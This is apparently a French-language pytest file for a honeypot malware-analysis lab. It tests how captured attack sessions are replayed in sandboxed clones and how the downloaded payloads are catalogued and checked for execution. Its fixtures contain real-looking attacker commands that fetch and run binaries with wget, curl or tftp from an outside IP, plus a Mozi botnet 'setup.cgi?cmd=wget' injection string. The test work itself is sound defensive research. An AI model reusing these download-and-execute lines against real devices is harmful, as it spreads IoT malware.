# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""#4655 : charge déjà relayée par le banc copiée dans le catalogue du passage DeviceLab."""
import hashlib
import json
import os
import subprocess
from pathlib import Path

from devicelab import passage

PKG = Path(__file__).resolve().parents[1]
CTL = PKG / "sbin" / "secubox-devicelabctl"
ID = "20261210201518-98f4f999"
BANC_ID = "20261210113041-7b188544"
CHARGE = b"\x7fELF" + b"x" * 1000


def _racine(tmp_path, octets=len(CHARGE), verdict="relaye", dest="119.187.230.195/i", port=52039, lien=False):
    r = tmp_path / "r"
    (r / "data/devicelab/passages" / ID).mkdir(parents=True)
    b = r / "var/lib/secubox-sas-banc/passages" / BANC_ID
    (b / "catalogue").mkdir(parents=True)
    (b / "flux.jsonl").write_text(json.dumps({"proto": "http", "dest": dest, "port": port, "octets": octets,
                                              "verdict": verdict}) + "\n")
    if lien:
        (tmp_path / "secret").write_bytes(CHARGE)
        os.symlink(tmp_path / "secret", b / "catalogue" / "i")
    else:
        (b / "catalogue" / "i").write_bytes(CHARGE)
    return r


def _ctl(r, *args):
    env = {"SECUBOX_DEVICELAB_ESSAI": str(r), "PATH": "/usr/bin:/bin"}
    return subprocess.run([str(CTL), "catalogue-tirer", *args], capture_output=True, text=True, env=env)


def test_charge_relayee_copiee_et_auditee(tmp_path):
    r = _racine(tmp_path)
    p = _ctl(r, ID, "119.187.230.195", "52039", "i")
    assert p.returncode == 0, p.stderr
    sha = hashlib.sha256(CHARGE).hexdigest()
    assert p.stdout.strip() == sha
    f = r / "data/devicelab/passages" / ID / "catalogue" / "i"
    assert f.read_bytes() == CHARGE and (f.stat().st_mode & 0o777) == 0o640
    audit = (r / "var/log/secubox/audit.log").read_text()
    assert '"event":"devicelab_catalogue"' in audit and sha in audit


def test_refus_si_autre_hote_port_taille_ou_lien(tmp_path):
    for i, (kw, args) in enumerate([({}, ("1.2.3.4", "52039", "i")), ({}, ("119.187.230.195", "80", "i")),
                                    ({"octets": 5}, ("119.187.230.195", "52039", "i")),
                                    ({"verdict": "refuse"}, ("119.187.230.195", "52039", "i")),
                                    ({"lien": True}, ("119.187.230.195", "52039", "i"))]):
        r = _racine(tmp_path / str(i), **kw)
        p = _ctl(r, ID, *args)
        assert p.returncode == 1, (kw, args)
        assert not (r / "data/devicelab/passages" / ID / "catalogue" / "i").exists()


def test_arguments_invalides(tmp_path):
    r = _racine(tmp_path)
    for args in [("x", "1.2.3.4", "80", "i"), (ID, "a b", "80", "i"), (ID, "h", "0", "i"), (ID, "h", "70000", "i"),
                 (ID, "h", "80", "../i"), (ID, "h", "80", ".i"), (ID, "h", "80", "a..b")]:
        assert _ctl(r, *args).returncode == 2, args


def test_urls_de_la_session():
    info = {"commandes": [{"commande": "cd /tmp;wget http://119.187.230.195:52039/i ||curl -O "
                                       "http://119.187.230.195:52039/i;tftp -g x;wget https://ex.am-ple.net/a/b.sh?x=1"},
                          {"commande": "wget http://h/../..;ftp://f.example/m.arm7 http://1.2.3.4:99999/z"}]}
    assert passage._charges_de_session(info) == [("119.187.230.195", 52039, "i"), ("ex.am-ple.net", 443, "b.sh"),
                                                  ("f.example", 21, "m.arm7")]


class _Clone:
    def __init__(self, restant):
        self._r = restant

    def restant(self):
        return self._r


def test_observation_seulement_avec_charge():
    assert passage._duree_observation({"catalogue": []}, _Clone(300)) == 0
    assert passage._duree_observation({"catalogue": [{"nom": "i"}]}, _Clone(300)) == passage.OBSERVATION_APRES_REJEU
    # la réserve du redémarrage est gardée
    assert passage._duree_observation({"catalogue": [{"nom": "i"}]}, _Clone(passage.RESERVE_REDEMARRAGE - 5)) == 0
    assert passage._duree_observation({"catalogue": [{"nom": "i"}]}, _Clone(passage.RESERVE_REDEMARRAGE + 7)) == 7


def test_rejeu_tient_la_session_apres_la_derniere_commande():
    """La victime répond APRÈS la dernière commande (téléchargement lent) : la session reste ouverte, la suite est
    rattachée à la dernière étape ; sans `tenir`, la connexion est fermée aussitôt (comportement du lot 1)."""
    import socket
    import threading
    import time
    from devicelab import rejeu_reseau as rr

    def victime(srv, recus):
        c, _ = srv.accept()
        with c:
            c.sendall(b"login ok\r\n# ")
            c.recv(1024)
            time.sleep(rr.SILENCE + 0.3)  # le rejeu a fini de lire l'étape
            try:
                c.sendall(b"charge executee\r\n")
                recus.append(c.recv(16) == b"")  # fermeture propre par le rejeu, après la fin de « tenir »
            except OSError:
                recus.append(False)

    for tenir, attendu in ((3.0, True), (0.0, False)):
        srv = socket.socket()
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        recus: list = []
        th = threading.Thread(target=victime, args=(srv, recus))
        th.start()
        old = rr._cible_ok
        rr._cible_ok = lambda h: True
        try:
            r = rr.rejouer(srv.getsockname(), {"commandes": [{"n": 1, "commande": "wget x;./i"}]}, 20,
                           (time.time(), rr._uptime()), tenir=tenir)
        finally:
            rr._cible_ok = old
        th.join(10)
        srv.close()
        assert ("charge executee" in r["etapes"][0]["sortie"]) is attendu, tenir


def test_charge_vue_par_qemu_ou_par_nom():
    assert passage._charge_vue({"exe": "/usr/bin/qemu-mips", "cmdline": "dvrHelper"}, {"i"})  # renommée : qemu
    assert passage._charge_vue({"exe": "/tmp/i (deleted)", "cmdline": "./i"}, {"i"})
    assert not passage._charge_vue({"exe": "/bin/busybox", "cmdline": "sh"}, {"i"})
    assert not passage._charge_vue({"exe": "/bin/busybox", "cmdline": "wget http://h/i"}, {"i"})


class _Veille:
    def verifier(self):
        pass


class _CloneNom:
    nom = "devlab-20261210201518-98f4f999"


def _faux_ctl(sorties):
    import subprocess as sp

    def ctl(verbe, *args, delai=60):
        assert verbe == "processus" and args == (_CloneNom.nom,)
        s = sorties.pop(0) if sorties else '{"processus": [], "ecoute_tcp": []}'
        return sp.CompletedProcess([], 0 if s is not None else 1, s or "", "")
    return ctl


def test_evaluation_executee_non_vue_non_evaluee(monkeypatch):
    import time
    monkeypatch.setattr(passage, "RELEVE_PROCESSUS", 0.01)
    r = {"catalogue": [{"nom": "i"}]}
    monkeypatch.setattr(passage, "ctl", _faux_ctl(['{"processus": [{"pid": 7, "exe": "/usr/bin/qemu-mips", "cmdline": "./i", "comm": "i"}], "ecoute_tcp": [23]}']))
    passage._evaluer_execution(r, _CloneNom(), _Veille(), time.monotonic())
    assert r["execution_charge"]["statut"] == "executee" and r["execution_charge"]["preuves"][0]["pid"] == 7
    r = {"catalogue": [{"nom": "i"}]}
    monkeypatch.setattr(passage, "ctl", _faux_ctl(['{"processus": [{"pid": 1, "exe": "/bin/busybox", "cmdline": "init"}], "ecoute_tcp": []}']))
    passage._evaluer_execution(r, _CloneNom(), _Veille(), time.monotonic())
    assert r["execution_charge"] == {"statut": "non_vue", "releves": 1, "preuves": []}
    r = {"catalogue": [{"nom": "i"}]}
    monkeypatch.setattr(passage, "ctl", _faux_ctl([None]))
    passage._evaluer_execution(r, _CloneNom(), _Veille(), time.monotonic())
    assert r["execution_charge"]["statut"] == "non_evaluee"


def test_ctl_processus_refuse_un_nom_invalide(tmp_path):
    env = {"SECUBOX_DEVICELAB_ESSAI": str(tmp_path), "PATH": "/usr/bin:/bin"}
    for nom in ("x", "devlab-../1", "devlab-20261210201518-98f4f99"):
        assert subprocess.run([str(CTL), "processus", nom], capture_output=True, env=env).returncode == 2


def test_annonces_du_ver(tmp_path):
    (tmp_path / "c2").mkdir()
    (tmp_path / "c2" / "001.bin").write_bytes(b"GET /setup.cgi?cmd=wget%20http://192.168.1.1:8088/Mozi.m%20-O ..."
                                              b" wget http://192.168.1.1:8088/Mozi.m ; http://h:8088/Mozi.a")
    (tmp_path / "flux.jsonl").write_bytes(b'{"dest":"x/shell?wget+http://192.168.1.1:8088/Mozi.7"}\n'
                                          b'{"dest":"http://h:99999/z http://h:1/../x"}\n')
    assert passage._annonces(tmp_path) == [(8088, "Mozi.m"), (8088, "Mozi.a"), (8088, "Mozi.7")]


def test_seconde_charge_tiree_du_clone_seulement(tmp_path, monkeypatch):
    import http.server
    import threading

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200 if self.path == "/Mozi.m" else 404)
            self.end_headers()
            if self.path == "/Mozi.m":
                self.wfile.write(CHARGE)

        def log_message(self, *a):
            pass

    srv = http.server.HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    port = srv.server_address[1]
    # adresse hors pont : refus avant toute socket
    assert passage._tirer_seconde("127.0.0.1", port, "Mozi.m", tmp_path)["statut"] == "cible_hors_pont"
    monkeypatch.setattr(passage.rejeu_reseau, "_cible_ok", lambda a: True)
    r = passage._tirer_seconde("127.0.0.1", port, "Mozi.m", tmp_path)
    assert r["statut"] == "tiree" and r["sha256"] == hashlib.sha256(CHARGE).hexdigest()
    assert (tmp_path / "secondes" / r["sha256"]).read_bytes() == CHARGE
    assert passage._tirer_seconde("127.0.0.1", port, "Mozi.a", tmp_path)["statut"] == "refus_ou_vide"

    class C:
        adresse = "127.0.0.1"
        nom = "devlab-x"
    appels = []
    monkeypatch.setattr(passage, "ctl", lambda *a, **k: appels.append(a) or __import__("subprocess").CompletedProcess(a, 0, "", ""))
    (tmp_path / "c2").mkdir()
    (tmp_path / "c2" / "1").write_bytes(b"wget http://192.168.1.1:8088/Mozi.m")  # gabarit : port faux
    rap = {"catalogue": [{"nom": "i", "sha256": hashlib.sha256(CHARGE).hexdigest()}]}
    passage._suivre_annonces(rap, C(), tmp_path, [23, port])  # 23 = service du modèle, jamais demandé
    passage._suivre_annonces(rap, C(), tmp_path, [23, port])  # déjà tirée : rien de plus
    srv.shutdown()
    assert [(x["port"], x["statut"]) for x in rap["secondes_charges"]] == [(8088, "echec"), (port, "tiree")]
    assert rap["secondes_charges"][-1]["identique_a_la_charge"] is True
    sha = hashlib.sha256(CHARGE).hexdigest()
    assert appels == [("charge-arreter", "devlab-x", tmp_path.name),  # première arrêtée d'abord : seconde seule
                      ("seconde-executer", "devlab-x", tmp_path.name, sha, "Mozi.m")]  # exécutée, même identique
    assert rap["secondes_charges"][-1]["lancee"] is True and rap["execution_seconde"]["statut"] == "non_vue"


def test_nom_lance_sous_qemu():
    q = {"exe": "/usr/bin/qemu-mips", "cmdline": "/usr/libexec/qemu-binfmt/mips-binfmt-P ./Mozi.m ./Mozi.m"}
    assert passage._nom_lance(q) == "Mozi.m"
    assert passage._nom_lance({"exe": "/bin/busybox", "cmdline": "./i"}) == "i"


def test_seconde_evaluee_a_part(monkeypatch):
    import time
    monkeypatch.setattr(passage, "RELEVE_PROCESSUS", 0.01)
    procs = [{"pid": 7, "exe": "/usr/bin/qemu-mips", "cmdline": "/usr/libexec/qemu-binfmt/mips-binfmt-P ./i ./i"},
             {"pid": 9, "exe": "/usr/bin/qemu-mips", "cmdline": "/usr/libexec/qemu-binfmt/mips-binfmt-P ./Mozi.m ./Mozi.m"}]
    r = {"catalogue": [{"nom": "i"}], "execution_seconde": {"nom": "Mozi.m", "sha256": "0" * 64, "statut": "non_vue", "preuves": []}}
    monkeypatch.setattr(passage, "ctl", _faux_ctl([json.dumps({"processus": procs, "ecoute_tcp": []})]))
    passage._evaluer_execution(r, _CloneNom(), _Veille(), time.monotonic())
    assert [p["pid"] for p in r["execution_charge"]["preuves"]] == [7]
    assert r["execution_seconde"]["statut"] == "executee" and [p["pid"] for p in r["execution_seconde"]["preuves"]] == [9]


def test_ctl_seconde_executer_refuse(tmp_path):
    env = {"SECUBOX_DEVICELAB_ESSAI": str(tmp_path), "PATH": "/usr/bin:/bin"}
    sha = "0" * 64
    for args in [("devlab-" + ID, "20261210201518-98f4f990", sha, "Mozi.m"),  # NOM et ID différents
                 ("devlab-" + ID, ID, "xyz", "Mozi.m"), ("devlab-" + ID, ID, sha, "../x"), ("devlab-" + ID, ID, sha)]:
        assert subprocess.run([str(CTL), "seconde-executer", *args], capture_output=True, env=env).returncode == 2, args


def test_ctl_charge_arreter_refuse(tmp_path):
    env = {"SECUBOX_DEVICELAB_ESSAI": str(tmp_path), "PATH": "/usr/bin:/bin"}
    for args in [("devlab-" + ID, "20261210201518-98f4f990"), ("x", ID), ("devlab-" + ID,)]:
        assert subprocess.run([str(CTL), "charge-arreter", *args], capture_output=True, env=env).returncode == 2, args


def test_relecture_catalogue_repertoire_lien_ou_fifo_refuses(tmp_path):
    """Relecture #4655 : catalogue/ remplacé par un lien vers un répertoire root, flux.jsonl lien, ou charge FIFO :
    refus sans blocage (parcours par descripteurs, O_NOFOLLOW, O_NONBLOCK, S_ISREG)."""
    # catalogue/ lien vers un autre répertoire contenant un « i » de la bonne taille
    r = _racine(tmp_path / "a")
    b = r / "var/lib/secubox-sas-banc/passages" / BANC_ID
    autre = tmp_path / "root_dir"
    autre.mkdir()
    (autre / "i").write_bytes(CHARGE)
    (b / "catalogue" / "i").unlink()
    (b / "catalogue").rmdir()
    os.symlink(autre, b / "catalogue")
    assert _ctl(r, ID, "119.187.230.195", "52039", "i").returncode == 1
    # flux.jsonl lien
    r = _racine(tmp_path / "b")
    b = r / "var/lib/secubox-sas-banc/passages" / BANC_ID
    (tmp_path / "flux").write_bytes((b / "flux.jsonl").read_bytes())
    (b / "flux.jsonl").unlink()
    os.symlink(tmp_path / "flux", b / "flux.jsonl")
    assert _ctl(r, ID, "119.187.230.195", "52039", "i").returncode == 1
    # charge FIFO : refus immédiat (timeout du test = blocage)
    r = _racine(tmp_path / "c")
    b = r / "var/lib/secubox-sas-banc/passages" / BANC_ID
    (b / "catalogue" / "i").unlink()
    os.mkfifo(b / "catalogue" / "i")
    env = {"SECUBOX_DEVICELAB_ESSAI": str(r), "PATH": "/usr/bin:/bin"}
    p = subprocess.run([str(CTL), "catalogue-tirer", ID, "119.187.230.195", "52039", "i"], capture_output=True,
                       env=env, timeout=20)
    assert p.returncode == 1
